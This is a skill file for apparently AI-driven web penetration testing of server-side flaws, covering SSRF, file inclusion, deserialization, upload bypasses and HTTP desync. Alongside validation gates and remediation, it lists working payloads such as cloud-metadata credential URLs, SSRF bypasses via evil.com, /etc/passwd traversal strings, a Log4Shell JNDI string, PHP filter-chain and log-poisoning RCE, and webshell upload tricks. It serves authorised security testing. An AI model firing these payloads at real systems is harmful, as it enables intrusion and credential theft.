---
name: web-server-side
description: >-
  Hunt server-side request and processing flaws. Covers SSRF (blind + full-read,
  cloud-metadata escalation on AWS/GCP/Azure, IMDSv2, DNS rebinding, parser-
  confusion and encoding bypasses, gopher→Redis), file inclusion & path traversal
  (LFI/RFI, /etc/passwd, PHP filter-chain RCE, log poisoning, wrappers), insecure
  deserialization (Java ysoserial, PHP phpggc, Python pickle, .NET BinaryFormatter,
  Ruby Marshal, Log4Shell/JNDI), malicious file upload (webshell RCE, SVG/HTML XSS,
  bypass table — double extension, magic bytes, null byte, .htaccess, polyglot, zip
  slip), and the HTTP request/response desync family (request smuggling CL.TE/TE.CL/
  H2.CL/H2.TE, web cache poisoning & deception, host-header injection → reset
  poisoning / routing SSRF / OAuth issuer). Use when a server fetches a URL, reads a
  file by name, deserializes input, accepts uploads, or sits behind a CDN/reverse
  proxy. SQLi/NoSQLi/LDAP/cmdi/SSTI/XXE are owned by `web-injection`; client-side
  trust bugs by `web-client-side`. Follows `methodology`.
---

# Web Server-Side Request & Processing

The server acts on attacker input by making a request, reading a file,
reconstructing an object, storing a file, or parsing an HTTP stream. Run
`methodology` first — blind classes here are **OOB or it didn't happen**, and
nothing destructive runs on production.

---

## SSRF (server-side request forgery)

**Detect** — any parameter that is a URL, hostname, or fetched reference: image/
avatar import, webhook, link preview, PDF/screenshot generator, `url=`/`next=`/
`dest=`/`callback=`, XML/SVG (→ `web-injection` XXE), file-fetch, SSO metadata URL.

**Blind first, always via OOB:**
```
value = http://<OAST>.oast.fun/ssrf.<unique-tag>   → callback = SSRF confirmed
```
**Then, only via a confirmed channel, escalate to cloud metadata:**
```
AWS IMDSv1:  http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
AWS IMDSv2:  needs PUT token — chain only if the fetch allows setting X-aws-ec2-metadata-token
GCP:         http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
             (header Metadata-Flavor: Google)
Azure:       http://169.254.169.254/metadata/instance?api-version=2021-02-01  (header Metadata: true)
```
**Bypasses** when a filter blocks `169.254.169.254`/internal ranges:
```
redirect-follow to an attacker 302 → internal; DNS rebinding (TTL-0 host);
http://169.254.169.254@evil.com ; http://[::ffff:169.254.169.254] ; http://2130706433
(decimal) / 0x A9FE A9FE (hex) / octal; http://127.0.0.1.nip.io; gopher:// → Redis/
other line protocols; file:// (only if confirmed).
```
Proof = internal data returned or credentials retrieved — a bare DNS ping with no
internal access is Low/rejected. SSRF→cloud-metadata→IAM creds = Critical.

## File inclusion & path traversal (LFI/RFI)

```
../../../../etc/passwd          ..%2f..%2f..%2fetc%2fpasswd      ....//....//etc/passwd
..%252f (double-encode)         /etc/passwd%00 (null, legacy)    C:\windows\win.ini
# PHP wrappers / filter-chain RCE (no upload needed):
php://filter/convert.base64-encode/resource=config.php
php://filter/chain|...|...     (generate a webshell purely via filter chaining)
data://text/plain;base64,<payload>     expect://id     zip:// / phar:// (deser trigger)
# log poisoning → RCE: inject PHP into User-Agent/access log, then include the log
# RFI (needs allow_url_include): ?page=http://OAST/shell.txt
```
Blind/OOB LFI confirmation when content isn't reflected. Read = High; RCE (filter
chain / log poison / wrapper) = Critical. FP discipline: a 500 is not a read —
show file contents.

## Insecure deserialization

Fingerprint the format, then gadget-chain (RCE almost always Critical):
```
Java:   rO0 / AC ED 00 05 base64/bytes;  ysoserial CommonsCollections/etc;  Log4Shell
        ${jndi:ldap://OAST/x} in any logged field (CVE-2021-44228)
PHP:    O:8:"..." object-injection → phpggc gadget; also phar:// metadata deser
Python: pickle.loads → __reduce__ RCE;  stack trace shows `pickle`/`cPickle`
.NET:   BinaryFormatter / Json.NET TypeNameHandling;  ViewState (→ framework notes)
Ruby:   Marshal.load → gadget
```
**Confirm non-destructively first** (OOB callback from an inert gadget), then
hand the full RCE PoC to a human if the program requires caution. Don't auto-run
destructive gadgets on production.

## Malicious file upload

Detect: any `/upload`, `/avatar`, `/profile-picture`, `/attachment`, `/import`,
document/image processor. Goal: RCE (webshell), stored XSS (SVG/HTML), SSRF/XXE
(SVG/DOCX), or traversal.

| Bypass | Technique |
|---|---|
| double extension | `shell.php.jpg` (server checks last ext only) / `shell.jpg.php` |
| magic bytes | prepend `GIF89a`/PNG header to a PHP file |
| content-type | set `Content-Type: image/png` on a script |
| case / alt ext | `.pHp`, `.php5`, `.phtml`, `.asp;.jpg`, `.svg`, `.xhtml` |
| `.htaccess` | upload one enabling execution of an innocuous extension |
| null byte | `shell.php%00.jpg` (legacy) |
| SVG/HTML | `<svg><script>…</script>` → stored XSS; SVG with XXE DTD |
| DOCX/XLSX | embedded XXE in `document.xml` |
| zip slip | `../../../../var/www/shell.php` inside an archive |
| polyglot | valid-image + valid-script in one file |
Validate: request the uploaded file directly and prove execution (`whoami`) for
RCE, or the payload firing for XSS. A stored file that's never served/executed
isn't RCE.

## HTTP request/response desync family

**Request smuggling** — front-end and back-end disagree on message boundaries:
```
CL.TE / TE.CL      Content-Length vs Transfer-Encoding disagreement (classic)
H2.CL / H2.TE      HTTP/2 downgrade smuggling into an HTTP/1.1 back-end
```
Detect with Burp **HTTP Request Smuggler** / `smuggler.py` / `h2csmuggler`. Confirm
with the **time-delay** technique (a smuggled request that stalls the next
victim's response). Impact: cache poisoning for other users, credential capture
via smuggled `X-Forwarded-*`, auth bypass to internal paths → High/Critical on
CDN+origin stacks.

**Web cache poisoning / deception (WCD):**
```
poison via unkeyed input (X-Forwarded-Host/-Scheme/-Port, duplicate params) that
  reflects into a cacheable response served to others;
deception: /account.php/nonexistent.css → CDN caches a victim's authenticated page
  (Omer Gil classic + Kettle 2024 path-normalization WCD vs Cloudflare/Fastly/GCP).
```
Signal = your injected content served back to a *different* user from cache.
Host-header poisoning that reaches app logic but isn't cached → host-header below.

**Host-header injection:**
```
password-reset poisoning → reset link uses attacker Host → ATO (chain in web-auth)
routing SSRF: Host selects upstream → internal/metadata
X-Original-URL / X-Rewrite-URL path override → ACL bypass
OAuth issuer / absolute-URL-in-email poisoning
Duplicate/whitespace Host, X-Forwarded-Host
```
High/Critical when it reaches ATO or mass cache poisoning; header-absence alone is
not a finding.

---

## Validation gates

| Class | Proof |
|---|---|
| SSRF | internal data / cloud creds returned (not a bare DNS ping) |
| LFI | file contents shown; RCE path demonstrated |
| deserialization | OOB callback / command output from the gadget |
| upload | direct request executes the file / XSS fires |
| smuggling | time-delay confirmed or a cross-user cache/credential capture |
| cache poisoning | your content served to a different user from cache |
| host-header | reset email / cached response uses the injected host |

## Remediation (concise)

SSRF: allow-list egress destinations, block link-local/RFC1918, pin DNS, require
IMDSv2, strip redirects. LFI: canonicalize + allow-list paths, no user input to
`include`. Deserialization: don't deserialize untrusted data; use safe formats /
allow-listed types. Upload: validate type server-side by content, store outside
webroot, randomize names, serve with a non-executing content-type. Desync: normalize
on one parser, reject ambiguous CL/TE, key caches on all request-influencing inputs,
use an absolute configured hostname not the Host header.

## Handoffs

- Interpreter injection (SQLi/SSTI/XXE/cmdi) → `web-injection`.
- The ATO chain a reset-poisoning or SSRF-to-token enables → `web-auth-access-control`.
- Client-side cache/redirect interplay, CSRF → `web-client-side`.
- Cloud-metadata creds, once obtained, are an IAM problem (out of this library's
  three-domain scope) — report the SSRF→creds chain itself as the finding.
- Verify-or-kill, OOB gate → `methodology`. Write-up → `reporting`.
